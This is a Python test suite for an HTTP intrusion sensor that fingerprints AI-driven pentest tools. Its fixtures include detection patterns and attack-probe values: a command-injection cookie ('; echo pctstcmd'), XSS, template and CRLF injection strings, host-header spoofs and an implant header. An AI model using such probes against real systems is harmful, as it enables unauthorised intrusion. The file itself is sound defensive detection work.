    check("ua parser: nested comment consumed as one",
          prods == [b"x", b"y"])
    check("ua parser: backslash escapes the separator",
          b"d;e" in comments)
    check("ua parser: empty UA yields nothing",
          hw.parse_user_agent(b"") == ([], []))
    # A product named only in a comment is a comment, not a product.
    prods, comments = hw.parse_user_agent(b"Mozilla/5.0 (norma/0.4 inside)")
    check("ua parser: a name inside a comment is not product[0]",
          prods[0] == b"Mozilla")


def test_tier_t_agent_ua():
    for ua, tool in (
            (b"artex-enrich/1.0", "ARTEX"),
            (b"norma/0.4", "norma (ARTEX agent library)"),
            (b"HexStrike-HTTP-Framework/1.0 (Advanced Security Testing)",
             "HexStrike"),
            (b"HexStrike-BrowserAgent/1.0 (Security Testing)", "HexStrike"),
            (b"pentestcode/stable/0.2.6/cli", "PentestCode"),
            (b"antifox-enrich/1.0", "AntiFox (ARTEX fork)")):
        out = _tt_feed(ua=ua)
        check(f"T01 fires on {ua.split(b'/')[0].decode()}",
              _tt_codes(out) == ["HTTP-109"])
        # Guarded, not indexed. This loop used to take [0] outright, so a
        # register row breaking raised an IndexError and aborted the WHOLE
        # self-test: the bite harness then saw a traceback with no result
        # line and scored it a single failure, hiding how much the mutation
        # really broke. Each row must fail on its own.
        hits = [f for f in out if f.code == "HTTP-109"]
        hit = hits[0] if hits else None
        check(f"T01 names the tool for {ua.split(b'/')[0].decode()}",
              hit is not None and hit.evidence["tool"] == tool)
        check(f"T01 high severity for {ua.split(b'/')[0].decode()}",
              hit is not None and hit.severity == hw.HIGH)
    # version bump does not break it
    check("T01 survives a version bump",
          _tt_codes(_tt_feed(ua=b"norma/9.99")) == ["HTTP-109"])
    # the name only as a later product, or in free text, must not match
    check("T01 silent when the token is not the first product",
          _tt_codes(_tt_feed(ua=b"Mozilla/5.0 norma/0.4")) == [])
    check("T01 silent on an ordinary browser UA",
          _tt_codes(_tt_feed(
              ua=b"Mozilla/5.0 (Windows NT 10.0; Win64) Chrome/120")) == [])
    check("T01 silent when the name appears only in a comment",
          _tt_codes(_tt_feed(ua=b"Mozilla/5.0 (artex-enrich note)")) == [])
    check("T01 carries the operator-editable note",
          "operator" in [f for f in _tt_feed(ua=b"norma/0.4")
                         if f.code == "HTTP-109"][0].evidence["note"])


def test_t01_antifox_fork():
    """AntiFox: an ARTEX fork that renamed the product token.

    The fork is the failure mode this register exists for - the parent's row
    does not cover it, so before this row HTTP-109 saw nothing. These cases
    are the preflight's, and they all turn on parse_user_agent taking the
    FIRST product token and the lookup lowercasing it.
    """
    for ua, why in ((b"antifox-enrich/1.0", "the marker as published"),
                    (b"antifox-enrich/2.4.1", "a version bump"),
                    (b"AntiFox-Enrich/1.0", "different letter case"),
                    (b"ANTIFOX-ENRICH/1.0", "all caps"),
                    (b"antifox-enrich/1.0 (linux)", "a trailing comment"),
                    (b"antifox-enrich", "no version at all")):
        out = _tt_feed(ua=ua)
        check(f"T01 AntiFox fires on {ua.decode()} ({why})",
              _tt_codes(out) == ["HTTP-109"])
        # Guarded rather than indexed: if the row is ever dropped nothing
        # fires, and an IndexError here would abort the whole test and hide
        # every case after it. Each case must fail on its own.
        hits = [f for f in out if f.code == "HTTP-109"]
        hit = hits[0] if hits else None
        check(f"T01 AntiFox names the fork, not the parent, for {why}",
              hit is not None
              and hit.evidence["tool"] == "AntiFox (ARTEX fork)")
        check(f"T01 AntiFox cites its own source for {why}",
              hit is not None and hit.evidence["source_repo"]
              == "enrich/enrich.go (AntiFox-AI/antifox)")
        check(f"T01 AntiFox is high severity for {why}",
              hit is not None and hit.severity == hw.HIGH)
    # Near misses. The register is an exact product-token match, so a name
    # that merely contains or extends the marker is a different product.
    for ua, why in ((b"antifox/1.0", "a shorter name"),
                    (b"antifox-enricher/1.0", "a longer name"),
                    (b"antifoxenrich/1.0", "no hyphen"),
                    (b"antifox-enrich-probe/1.0", "a suffixed name"),
                    (b"Mozilla/5.0 antifox-enrich/1.0", "not the first "
                     "product"),
                    (b"Mozilla/5.0 (antifox-enrich/1.0)", "only in a "
                     "comment"),
                    (b"Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                     b"Chrome/143.0.0.0", "an ordinary browser")):
        check(f"T01 AntiFox silent on {why}", _tt_codes(_tt_feed(ua=ua)) == [])
    # The parent must still be the parent.
    par = [f for f in _tt_feed(ua=b"artex-enrich/1.0")
           if f.code == "HTTP-109"]
    check("T01 AntiFox did not displace ARTEX",
          bool(par) and par[0].evidence["tool"] == "ARTEX")
    # Both families, since the register is read above TCP either way.
    for fam, src in (("v4", "10.0.0.9"), ("v6", "2001:db8::9")):
        w = hw.HttpWatch()
        got = [f.code for f in w.feed(
            "t01af" + fam, src, "10.0.0.2", 80,
            _tt_req(ua=b"antifox-enrich/1.0"), True, now=1.0)
            if f.code in hw.TOOL_MARKER_CODES]
        check(f"T01 AntiFox fires over IP{fam}", got == ["HTTP-109"])


def test_t01_register_is_pinned():
    """The register's membership, so a row cannot go missing unnoticed.

    Nothing asserted this before: a dropped row would have failed no test and
    the tool it covered would simply have stopped being seen.
    """
    want = {b"artex-enrich", b"antifox-enrich", b"norma",
            b"hexstrike-http-framework", b"hexstrike-browseragent",
            b"pentestcode",
            b"redamon-aisurfacerecon", b"redamon-cachepoison",
            b"bugtraceai", b"bugtraceai-api", b"bugtraceai-authprobe",
            b"bugtraceai-authzprobe", b"cyberstrike"}
    check("T01: the register holds exactly these thirteen product tokens",
          set(hw.TOOL_MARKER_AGENT_UAS) == want)
    for k in hw.TOOL_MARKER_AGENT_UAS:
        check(f"T01: {k.decode()} is stored lowercased, as the lookup "
              f"expects", k == k.lower())
        tool, repo, marker = hw.TOOL_MARKER_AGENT_UAS[k]
        check(f"T01: {k.decode()} names a tool, a source and a marker",
              bool(tool) and bool(repo) and bool(marker))


def test_tier_t_webshell_ua():
    out = _tt_feed(ua=b"Mozilla/5.0 (compatible; CyberStrikeAI-WebShell/1.0)")
    check("T03 fires on the webshell comment element",
          _tt_codes(out) == ["HTTP-111"])
    f = [x for x in out if x.code == "HTTP-111"][0]
    check("T03 is critical", f.severity == hw.CRITICAL)
    check("T03 names CyberStrikeAI", f.evidence["tool"] == "CyberStrikeAI")
    check("T03 survives a version bump",
          _tt_codes(_tt_feed(
              ua=b"Mozilla/5.0 (compatible; CyberStrikeAI-WebShell/2.7)"))
          == ["HTTP-111"])
    check("T03 silent when the name is only free text, no slash/version",
          _tt_codes(_tt_feed(
              ua=b"Mozilla/5.0 (CyberStrikeAI WebShell manager)")) == [])
    check("T03 silent when the name is a bare product token, not a comment",
          _tt_codes(_tt_feed(ua=b"CyberStrikeAI-WebShell/1.0")) == [])


def test_tier_t_xss_probe():
    out = _tt_feed(target=b"/search?q=%3ChexstrikeXSSTest123%3E")
    check("T02 fires on the percent-encoded probe value",
          _tt_codes(out) == ["HTTP-110"])
    f = [x for x in out if x.code == "HTTP-110"][0]
    check("T02 reports the parameter name", f.evidence["param"] == "q")
    check("T02 reports the decoded marker",
          f.evidence["marker"] == "<hexstrikeXSSTest123>")
    # whatever the form field is named
    check("T02 fires regardless of the parameter name",
          _tt_codes(_tt_feed(
              target=b"/x?comment=%3ChexstrikeXSSTest123%3E")) == ["HTTP-110"])
    # second parameter
    check("T02 finds it in a later parameter",
          _tt_codes(_tt_feed(
              target=b"/x?a=1&b=%3ChexstrikeXSSTest123%3E")) == ["HTTP-110"])
    # raw (un-encoded) also decodes to the same value
    check("T02 fires on the raw-angle-bracket form too",
          _tt_codes(_tt_feed(
              target=b"/x?q=<hexstrikeXSSTest123>")) == ["HTTP-110"])
    # must be the WHOLE value, not a substring
    check("T02 silent when the token is only part of the value",
          _tt_codes(_tt_feed(
              target=b"/x?q=prefix%3ChexstrikeXSSTest123%3Esuffix")) == [])
    check("T02 silent when the marker is in the path, not a query value",
          _tt_codes(_tt_feed(
              target=b"/%3ChexstrikeXSSTest123%3E")) == [])
    check("T02 silent on an ordinary query",
          _tt_codes(_tt_feed(target=b"/search?q=hello&page=2")) == [])


def test_tier_t_implant_header():
    out = _tt_feed(extra=b"X-Implant-Token: 0123456789abcdef\r\n")
    check("T04 fires on the implant header",
          _tt_codes(out) == ["HTTP-112"])
    f = [x for x in out if x.code == "HTTP-112"][0]
    check("T04 is critical", f.severity == hw.CRITICAL)
    check("T04 records only the token length, never the value",
          f.evidence["token_length"] == 16
          and "0123456789abcdef" not in str(f.evidence))
    check("T04 is case-insensitive on the header name",
          _tt_codes(_tt_feed(extra=b"x-implant-token: abc\r\n"))
          == ["HTTP-112"])
    check("T04 silent without the header", _tt_codes(_tt_feed()) == [])
    check("T04 note states the Cookie malleable-mode gap",
          "Cookie" in f.evidence["note"])
    # The evidence must carry the length and NOTHING that could hold the
    # token value - any extra field is a leak.
    check("T04 evidence keys are exactly the non-secret set",
          set(f.evidence) == {"tool", "marker", "token_length",
                              "source_repo", "note"})
    # Presence is the whole header name, not a prefix: a different header
    # that merely starts with it must not fire.
    for name in (b"X-Implant-Token-Foo", b"X-Implant-Tokenization",
                 b"My-X-Implant-Token"):
        check(f"T04 silent on the look-alike header {name.decode()}",
              _tt_codes(_tt_feed(extra=name + b": x\r\n")) == [])


def test_tier_t_framework_markers():
    """RedAmon, BugTraceAI, Pentest-Swarm-AI, CyberStrike: HTTP-109 + 137."""
    ps = b"evil.pentestswarm.invalid"
    rd = b"rdmn0123456789.redamon-poc.invalid"
    fire = [("HTTP-109", t, ua, b"/", ()) for t, ua in (
        ("RedAmon", b"RedAmon-AISurfaceRecon/1.0"),
        ("RedAmon", b"RedAmon-CachePoison/1.0"),
        ("RedAmon", b"Mozilla/5.0 (compatible; RedAmon-JsRecon/1.0)"),
        ("RedAmon", b"Mozilla/5.0 (compatible; RedAmon/4.7)"),
        ("BugTraceAI", b"BugTraceAI/1.0 XSS-Fuzzer"),
        ("BugTraceAI", b"BugTraceAI-API/ai-validator"),
        ("BugTraceAI", b"BugTraceAI-AuthProbe/1.2"),
        ("BugTraceAI", b"BugTraceAI-AuthzProbe/1.2"),
        ("CyberStrike", b"cyberstrike"))]
    fire += [("HTTP-137", "Pentest-Swarm-AI", None, b"/",
              ((b"origin", b"https://" + ps),))]
    fire += [("HTTP-137", "Pentest-Swarm-AI", None, b"/", ((h, ps),))
             for h in (b"x-forwarded-host", b"x-host", b"x-forwarded-server",
                       b"x-http-host-override", b"forwarded")]
    fire += [("HTTP-137", "RedAmon", None, b"/", ((h, rd),))
             for h in (b"x-original-host", b"x-host-override",
                       b"x-forwarded-host-override")]
    fire += [("HTTP-137", "RedAmon", None, b"/",
              ((b"forwarded", b"host=" + rd + b";proto=https"),))]
    fire += [("HTTP-137", t, None, b"/p?a=1&u=" + v, ()) for t, v in (
        ("Pentest-Swarm-AI", b"https://" + ps + b"/pstest"),
        ("Pentest-Swarm-AI", b"https%3A%2F%2F" + ps + b"%2Fpstest"),
        ("Pentest-Swarm-AI", b"pstest%22%3E%3Cx-ps-reflect%3E"),
        ("Pentest-Swarm-AI", b"pstest%0d%0aX-Pentestswarm-CRLF:%20injected"),
        ("BugTraceAI", b"https://evil.bugtraceai.test/redirect-probe"),
        ("BugTraceAI", b"pp_bugtrace_12345"))]
    silent = [(ua, b"/", ()) for ua in (
        b"Mozilla/5.0 (compatible; redamon notes)",
        b"Mozilla/5.0 (compatible; notredamon/1.0)",
        b"Mozilla/5.0 (RedAmon/1.0beta fan site)", b"Mozilla/5.0 cyberstrike",
        b"cyberstriker/1.0", b"bugtrace/2.0", b"curl/8.5.0")]
    silent += [(None, b"/", (h,)) for h in (
        (b"origin", b"https://pentestswarm.ai"),
        (b"x-forwarded-host", ps + b".example.com"),
        (b"x-forwarded-host", b"redamon-poc.invalid"),
        (b"referer", b"https://" + ps))]
    silent += [(None, b"/?q=" + v, ()) for v in (
        b"about+https://" + ps + b"/pstest", b"pstest", b"pstestsafe",
        b"what+is+pp_bugtrace_12345")]

    def h1(ua, path, extra, s, d):
        w = hw.HttpWatch()
        raw = _tt_req(ua, path, b"".join(
            n + b": " + v + b"\r\n" for n, v in extra))
        return w.feed("m", s, d, 80, raw, True, now=1.0)

    def h2(ua, path, extra, s, d):
        b = (_hpack_literal(b":method", b"GET")
             + _hpack_literal(b":scheme", b"http")
             + _hpack_literal(b":path", path)
             + _hpack_literal(b":authority", b"v"))
        if ua is not None:
            b += _hpack_literal(b"user-agent", ua)
        for n, v in extra:
            b += _hpack_literal(n, v)
        w = hw.HttpWatch()
        w.feed("m", s, d, 8080, hw.H2_PREFACE, True, now=1.0)
        return w.feed("m", s, d, 8080,
                      _h2_frame_bytes(hw.FRAME_SETTINGS, 0, 0, b"")
                      + _h2_frame_bytes(hw.FRAME_HEADERS, hw.FLAG_END_HEADERS,
                                        1, b), True, now=1.0)

    for label, go, s, d in (
            ("h1 v4", h1, "10.0.0.9", "10.0.0.2"),
            ("h1 v6", h1, "2001:db8::9", "2001:db8::2"),
            ("h2c v4", h2, "10.0.0.9", "10.0.0.2"),
            ("h2c v6", h2, "2001:db8::9", "2001:db8::2")):
        for i, (code, tool, ua, path, extra) in enumerate(fire):
            hit = [f for f in go(ua, path, extra, s, d)
                   if f.code in hw.TOOL_MARKER_CODES]
            check(f"framework marker {label} fire {i} {tool}",
                  [(f.code, f.evidence["tool"]) for f in hit]
                  == [(code, tool)])
        for i, (ua, path, extra) in enumerate(silent):
            check(f"framework marker {label} silent {i}",
                  _tt_codes(go(ua, path, extra, s, d)) == [])


def test_tier_t_h2c():
    def hpack(n, v):
        return _hpack_literal(n, v)

    def blk(ua=None, path=b"/", extra=()):
        b = (hpack(b":method", b"GET") + hpack(b":scheme", b"http")
             + hpack(b":path", path) + hpack(b":authority", b"v"))
        if ua is not None:
            b += hpack(b"user-agent", ua)
        for n, v in extra:
            b += hpack(n, v)
        return b

    def feed_h2(bl, src="10.0.0.9", dst="10.0.0.2", port=8080):
        w = hw.HttpWatch()
        w.feed("h", src, dst, port, hw.H2_PREFACE, True, now=1.0)
        return w.feed("h", src, dst, port,
                      _h2_frame_bytes(hw.FRAME_SETTINGS, 0, 0, b"")
                      + _h2_frame_bytes(hw.FRAME_HEADERS, hw.FLAG_END_HEADERS,
                                        1, bl), True, now=1.0)

    check("T01 over h2c (HPACK UA)",
          "HTTP-109" in _tt_codes(feed_h2(blk(ua=b"norma/0.4"))))
    check("T03 over h2c",
          "HTTP-111" in _tt_codes(feed_h2(blk(
              ua=b"Mozilla/5.0 (compatible; CyberStrikeAI-WebShell/1.0)"))))
    check("T02 over h2c (:path query)",
          "HTTP-110" in _tt_codes(feed_h2(blk(
              path=b"/s?q=%3ChexstrikeXSSTest123%3E"))))
    check("T04 over h2c (HPACK header name)",
          "HTTP-112" in _tt_codes(feed_h2(blk(
              extra=[(b"x-implant-token", b"abcdef")]))))
    # T05 over h2c: the :path query, a single cookie field, and - the case
    # RFC 9113 8.2.3 allows and the preflight calls for - a cookie list
    # split across SEVERAL header fields.
    check("T05 over h2c (:path query)",
          "HTTP-135" in _tt_codes(feed_h2(blk(
              path=b"/s?q=%3Cpctsttag%3E"))))
    check("T05 over h2c (one cookie field)",
          "HTTP-135" in _tt_codes(feed_h2(blk(
              extra=[(b"cookie", b"sid=<pctsttag>")]))))
    check("T05 over h2c (cookie split across fields)",
          "HTTP-135" in _tt_codes(feed_h2(blk(
              extra=[(b"cookie", b"a=1"),
                     (b"cookie", b"sid=<pctsttag>"),
                     (b"cookie", b"b=2")]))))
    check("T05 over h2c (split echo payload across fields)",
          "HTTP-135" in _tt_codes(feed_h2(blk(
              extra=[(b"cookie", b"sid="),
                     (b"cookie", b"echo pctstcmd"),
                     (b"cookie", b"t=d")]))))
    check("T05 over h2c: an unmarked cookie list is silent",
          _tt_codes(feed_h2(blk(
              extra=[(b"cookie", b"a=1"), (b"cookie", b"b=2")]))) == [])


def test_tier_t_latch_and_allowlist():
    # Latch: a scan collapses to one finding; the next window carries hits.
    w = hw.HttpWatch()
    seen = []
    for i in range(6):
        seen += _tt_codes(w.feed("s", "10.0.0.9", "10.0.0.2", 80,
                                 _tt_req(ua=b"artex-enrich/1.0"), True,
                                 now=1.0 + i))
    check("latch: six requests in one window emit once", seen == ["HTTP-109"])
    nxt = w.feed("s", "10.0.0.9", "10.0.0.2", 80,
                 _tt_req(ua=b"artex-enrich/1.0"), True, now=1.0 + 4000)
    f = [x for x in nxt if x.code == "HTTP-109"][0]
    check("latch: the next window's finding carries the suppressed count",
          f.evidence.get("hits") == 5)
    check("latch: and names its window", f.evidence.get("window_seconds")
          == hw.WATCH_DEFAULTS.tool_marker_window)
    check("latch stat counts the suppressed",
          w.stats["tool_markers_suppressed"] == 5)

    # Distinct destinations do not share a latch key.
    w = hw.HttpWatch()
    a = _tt_codes(w.feed("d1", "10.0.0.9", "10.0.0.2", 80,
                         _tt_req(ua=b"artex-enrich/1.0"), True, now=1.0))
    b = _tt_codes(w.feed("d2", "10.0.0.9", "10.0.0.3", 80,
                         _tt_req(ua=b"artex-enrich/1.0"), True, now=1.5))
    check("latch: a second destination still fires", a == b == ["HTTP-109"])

    # Allowlist drops to info but still fires and still latches.
    cfg = hw.replace(hw.WATCH_DEFAULTS,
                     tool_marker_allow_src=frozenset({"10.0.0.9"}))
    out = _tt_feed(ua=b"artex-enrich/1.0", cfg=cfg)
    f = [x for x in out if x.code == "HTTP-109"][0]
    check("allowlist: a sanctioned source drops to info",
          f.severity == hw.INFO and f.evidence.get("allowlisted_source"))
    # Allowlist canonicalises, so a v6 source matches whatever its spelling.
    cfg6 = hw.replace(hw.WATCH_DEFAULTS,
                      tool_marker_allow_src=frozenset(
                          {hw.docker_canonical_host("2001:0db8::9")}))
    out = _tt_feed(ua=b"artex-enrich/1.0", cfg=cfg6,
                   src="2001:db8::9", dst="2001:db8::2")
    f = [x for x in out if x.code == "HTTP-109"][0]
    check("allowlist: canonical v6 source matches another spelling",
          f.severity == hw.INFO)


def test_tier_t_mss_reassembly():
    """feed() must reassemble a marker split across any segment boundary.

    The pcap-bridge concern, made portable: the UA header is delivered in
    chunks of 512, 64, 17, 4 and 1 byte, and one byte at a time, so a
    product token or the implant header name is split mid-value across a
    feed() boundary. The live path is just feed() over whatever the NIC
    hands it, so if this holds the segment size cannot matter.
    """
    cases = [
        (_tt_req(ua=b"HexStrike-HTTP-Framework/1.0 (Advanced Security "
                 b"Testing)"), "HTTP-109"),
        (_tt_req(ua=b"Mozilla/5.0 (compatible; CyberStrikeAI-WebShell/1.0)"),
         "HTTP-111"),
        (_tt_req(target=b"/f?q=%3ChexstrikeXSSTest123%3E"), "HTTP-110"),
        (_tt_req(extra=b"X-Implant-Token: 0123456789abcdef\r\n"),
         "HTTP-112"),
    ]
    for raw, expect in cases:
        for mss in (512, 64, 17, 4, 1):
            w = hw.HttpWatch()
            got = []
            for i in range(0, len(raw), mss):
                got += _tt_codes(w.feed(
                    f"mss{mss}", "10.0.0.9", "10.0.0.2", 80,
                    raw[i:i + mss], True, now=1.0))
            check(f"mss {mss}: {expect} fires when the marker is split "
                  f"(got {got})", got == [expect])


def test_tier_t_negative_controls():
    # The strings in a response body must stay silent (bodies never read).
    w = hw.HttpWatch()
    resp = (b"HTTP/1.1 200 OK\r\nContent-Length: 40\r\n\r\n"
            b"artex-enrich/1.0 X-Implant-Token hello!!")
    out = w.feed("r", "10.0.0.2", "10.0.0.9", 80, resp, False, now=1.0)
    check("negative: markers in a response body are silent",
          _tt_codes(out) == [])
    # The strings in a POST body must stay silent.
    body = b"ua=artex-enrich/1.0&x=%3ChexstrikeXSSTest123%3E"
    post = (b"POST /f HTTP/1.1\r\nHost: v\r\nContent-Type: "
            b"application/x-www-form-urlencoded\r\nContent-Length: "
            + str(len(body)).encode() + b"\r\n\r\n" + body)
    out = w.feed("p", "10.0.0.9", "10.0.0.2", 80, post, True, now=2.0)
    check("negative: markers in a POST body are silent",
          _tt_codes(out) == [])
    # A free-text UA comment that merely mentions a name stays silent.
    check("negative: a name in free-text UA comment is silent",
          _tt_codes(_tt_feed(
              ua=b"Mozilla/5.0 (we tested with HexStrike today)")) == [])


def test_tier_t_registry():
    for code, tier, sev in (("HTTP-109", "T", hw.HIGH),
                            ("HTTP-110", "T", hw.HIGH),
                            ("HTTP-111", "T", hw.CRITICAL),
                            ("HTTP-112", "T", hw.CRITICAL),
                            ("HTTP-136", "T", hw.CRITICAL),
                            ("HTTP-137", "T", hw.HIGH)):
        d = hw.FINDING_REGISTRY[code]
        check(f"{code} tier T", d.tier == tier)
        check(f"{code} severity", d.severity == sev)
        check(f"{code} confidence exact", d.confidence == hw.EXACT)
        check(f"{code} carries no CVE", d.cves == ())
    check("Tier T codes are the seven", hw.TOOL_MARKER_CODES ==
          {"HTTP-109", "HTTP-110", "HTTP-111", "HTTP-112", "HTTP-135",
           "HTTP-136", "HTTP-137"})
    check("Tier T codes are NOT in the attack-dedup set (own latch)",
          not (hw.TOOL_MARKER_CODES & hw.ATTACK_CODES))


# ---------------------------------------------------------------------------
# T05: PentestCode injection-probe markers (HTTP-135)
# ---------------------------------------------------------------------------

def _t5_q(marker: bytes) -> bytes:
    """A marker as a percent/plus-encoded whole query value."""
    import urllib.parse as _up
    return b"/item?q=" + _up.quote_plus(marker.decode("latin-1")).encode()


def test_t05_register_is_assembled_from_the_constants():
    check("T05: six tag/command payloads",
          len(hw.TOOL_MARKER_PCTST_TAG) == 6)
    check("T05: nine template probes",
          len(hw.TOOL_MARKER_PCTST_MATH) == 9)
    check("T05: fifteen markers in all",
          len(hw.TOOL_MARKER_PCTST_ALL) == 15)
    check("T05: tag and template sets are disjoint",
          not (hw.TOOL_MARKER_PCTST_TAG & hw.TOOL_MARKER_PCTST_MATH))
    # Every value must be rebuildable from the two constants, which is what
    # the source cross-check compares against the tool's own source.
    for m in hw.TOOL_MARKER_PCTST_TAG:
        check(f"T05: {m!r} carries the nonce",
              hw.TOOL_MARKER_PCTST_NONCE in m)
    for m in hw.TOOL_MARKER_PCTST_MATH:
        check(f"T05: {m!r} carries the math marker",
              hw.TOOL_MARKER_PCTST_MATH_MARKER in m)
    check("T05: the split-cookie fragment is the echo payload's tail",
          hw.TOOL_MARKER_PCTST_SPLIT == b"echo pctstcmd")


def test_t05_query_carrier():
    for m in sorted(hw.TOOL_MARKER_PCTST_ALL):
        out = _tt_feed(target=_t5_q(m), flow=f"q{m}")
        check(f"T05 query: {m!r} fires", _tt_codes(out) == ["HTTP-135"])
    # The three byte sequences the preflight captured off the wire.
    for raw in (b"/item?q=%3Cpctsttag%3E&id=2",
                b"/item?q=%3B+echo+pctstcmd&id=2",
                b"/item?q=%7B%7B7919*6841%7D%7D&id=2"):
        check(f"T05 query: captured bytes {raw.decode()} fire",
              _tt_codes(_tt_feed(target=raw, flow=f"c{raw}")) == ["HTTP-135"])
    # The parameter name is the target's own field and is not constrained.
    check("T05 query: any parameter name carries it",
          _tt_codes(_tt_feed(
              target=b"/f?search=%3Cpctsttag%3E", flow="name")) == ["HTTP-135"])
    f = [x for x in _tt_feed(target=_t5_q(b"<pctsttag>"), flow="ev")
         if x.code == "HTTP-135"][0]
    check("T05 query: evidence names the carrier and parameter",
          f.evidence["carrier"] == "query" and f.evidence["param"] == "q")
    check("T05 query: evidence names the tool",
          f.evidence["tool"] == "PentestCode")
    check("T05: the editable-marker caveat rides along",
          "a quiet sensor is never proof of absence" in f.evidence["note"])


def test_t05_cookie_carrier():
    for m in sorted(hw.TOOL_MARKER_PCTST_ALL):
        # A cookie value is raw on the wire, so it is NOT decoded.
        out = _tt_feed(extra=b"Cookie: sid=" + m + b"\r\n", flow=f"ck{m}")
        check(f"T05 cookie: {m!r} fires", _tt_codes(out) == ["HTTP-135"])
    # The echo payload breaks at its own semicolon and arrives nameless.
    out = _tt_feed(extra=b"Cookie: sid=; echo pctstcmd; theme=d\r\n",
                   flow="split")
    check("T05 cookie: the split echo payload fires",
          _tt_codes(out) == ["HTTP-135"])
    f = [x for x in out if x.code == "HTTP-135"][0]
    check("T05 cookie: the split is recorded",
          f.evidence.get("split_at_cookie_separator") is True)
    check("T05 cookie: it reports the payload, not the fragment",
          f.evidence["marker"] == "; echo pctstcmd")
    # Surrounding cookies do not hide it, in either position.
    for ck in (b"a=1; sid=<pctsttag>; b=2",
               b"sid=<pctsttag>; b=2",
               b"a=1; sid=<pctsttag>"):
        check(f"T05 cookie: found among others ({ck.decode()})",
              _tt_codes(_tt_feed(extra=b"Cookie: " + ck + b"\r\n",
                                 flow=f"pos{ck}")) == ["HTTP-135"])


def test_t05_template_attribution_is_weaker():
    tag = [x for x in _tt_feed(target=_t5_q(b"<pctsttag>"), flow="a1")
           if x.code == "HTTP-135"][0]
    tpl = [x for x in _tt_feed(target=_t5_q(b"{{7919*6841}}"), flow="a2")
           if x.code == "HTTP-135"][0]
    check("T05: a nonce hit is attributed to the tool",
          "attribution" not in tag.evidence)
    check("T05: a template hit is attributed to the default probe only",
          tpl.evidence["attribution"] == "PentestCode default template probe")
    check("T05: and says why the attribution is weaker",
          "another scanner could choose the same two numbers"
          in tpl.evidence["note"])


def test_t05_negatives():
    cases = [
        ("the nonce alone is not a marker", dict(target=b"/a?q=pctst")),
        ("the nonce inside a token", dict(target=b"/a?q=xxpctstyy")),
        ("the marker as a substring of a longer value",
         dict(target=b"/a?q=how+to+use+%3Cpctsttag%3E")),
        ("the math marker with no template around it",
         dict(target=b"/a?q=7919*6841")),
        ("a template with the wrong numbers",
         dict(target=b"/a?q=%7B%7B7919*6842%7D%7D")),
        ("the marker as a parameter NAME, not a value",
         dict(target=b"/a?%3Cpctsttag%3E=1")),
        ("the marker in a cookie NAME, not a value",
         dict(extra=b"Cookie: <pctsttag>=1\r\n")),
        ("a cookie pair with no '=' that is not the split payload",
         dict(extra=b"Cookie: pctsttag\r\n")),
        ("the forked-from project's own User-Agent",
         dict(ua=b"opencode/1.0")),
        ("the name inside a User-Agent comment",
         dict(ua=b"Mozilla/5.0 (pentestcode; x)")),
    ]
    for name, kw in cases:
        check(f"T05 negative: {name}",
              _tt_codes(_tt_feed(flow=f"n{name}", **kw)) == [])
    # Bodies are never searched: form and JSON alike.
    for ctype, body in ((b"application/x-www-form-urlencoded",
                         b"q=%3Cpctsttag%3E"),
                        (b"application/json",
                         b'{"q":"<pctsttag>"}')):
        w = hw.HttpWatch()
        post = (b"POST /f HTTP/1.1\r\nHost: v\r\nContent-Type: " + ctype
                + b"\r\nContent-Length: " + str(len(body)).encode()
                + b"\r\n\r\n" + body)
        check(f"T05 negative: a marked {ctype.decode()} body is silent",
              _tt_codes(w.feed("b", "10.0.0.9", "10.0.0.2", 80, post, True,
                               now=1.0)) == [])
    # And a response body that merely contains one.
    w = hw.HttpWatch()
    doc = b"<pctsttag>"
    resp = (b"HTTP/1.1 200 OK\r\nContent-Length: " + str(len(doc)).encode()
            + b"\r\n\r\n" + doc)
    check("T05 negative: a marker reflected in a response body is silent",
          _tt_codes(w.feed("rb", "10.0.0.2", "10.0.0.9", 80, resp, False,
                           now=1.0)) == [])


def test_t05_user_agent_both_forms():
    for ua in (b"pentestcode",
               b"pentestcode/0.2.6",
               b"pentestcode/latest/0.2.6/cli",
               b"PentestCode/latest/0.2.6/cli",
               b"PENTESTCODE"):
        out = _tt_feed(ua=ua, flow=f"ua{ua}")
        check(f"T05 UA: {ua.decode()} fires T01", _tt_codes(out) == ["HTTP-109"])
    f = [x for x in _tt_feed(ua=b"pentestcode/latest/0.2.6/cli", flow="uaev")
         if x.code == "HTTP-109"][0]
    check("T05 UA: named as PentestCode", f.evidence["tool"] == "PentestCode")
    # The versioned form has THREE slashes; the name is taken up to the
    # first, which is what keeps it visible at all.
    prods, _ = hw.parse_user_agent(b"pentestcode/latest/0.2.6/cli")
    check("T05 UA: product name is taken up to the FIRST slash",
          prods == [b"pentestcode"])


def test_t05_latch_and_allowlist():
    # One finding per (code, src, dst) per window, like the rest of Tier T.
    w = hw.HttpWatch()
    req = _tt_req(target=_t5_q(b"<pctsttag>"))
    a = w.feed("l1", "10.0.0.9", "10.0.0.2", 80, req, True, now=1.0)
    b = w.feed("l2", "10.0.0.9", "10.0.0.2", 80, req, True, now=2.0)
    check("T05 latch: the first fires", _tt_codes(a) == ["HTTP-135"])
    check("T05 latch: the second is held down", _tt_codes(b) == [])
    c = w.feed("l3", "10.0.0.8", "10.0.0.2", 80, req, True, now=3.0)
    check("T05 latch: a different source is its own key",
          _tt_codes(c) == ["HTTP-135"])
    # An allowlisted source still reports, at info.
    cfg = hw.WatchConfig(tool_marker_allow_src=frozenset({"10.0.0.9"}))
    out = _tt_feed(target=_t5_q(b"<pctsttag>"), cfg=cfg, flow="allow")
    f = [x for x in out if x.code == "HTTP-135"]
    check("T05 allowlist: still reported", len(f) == 1)
    check("T05 allowlist: dropped to info",
          f and f[0].severity == hw.INFO
          and f[0].evidence.get("allowlisted_source") is True)


def test_t05_survives_segmentation():
    # The marker split across TCP segments, down to one byte at a time.
    for raw, where in ((_tt_req(target=_t5_q(b"<pctsttag>")), "query"),
                       (_tt_req(extra=b"Cookie: sid=<pctsttag>\r\n"),
                        "cookie"),
                       (_tt_req(extra=b"Cookie: sid=; echo pctstcmd; t=d\r\n"),
                        "split cookie")):
        for mss in (512, 64, 17, 4, 1):
            w = hw.HttpWatch()
            got = []
            for i in range(0, len(raw), mss):
                got += _tt_codes(w.feed(
                    f"seg{mss}{where}", "10.0.0.9", "10.0.0.2", 80,
                    raw[i:i + mss], True, now=1.0))
            check(f"T05 mss {mss}: the {where} marker still fires",
                  got == ["HTTP-135"])


# ---------------------------------------------------------------------------
# T06: HTTP-136 Oktos agent beacon, default profile
# ---------------------------------------------------------------------------
# Every field of one stage on one request. The fixtures are the SOCRadar
# captures and the lookalikes the preflight listed, which are the whole
# point: each lookalike shares one or two fields with the agent and must
# stay silent on the rest.

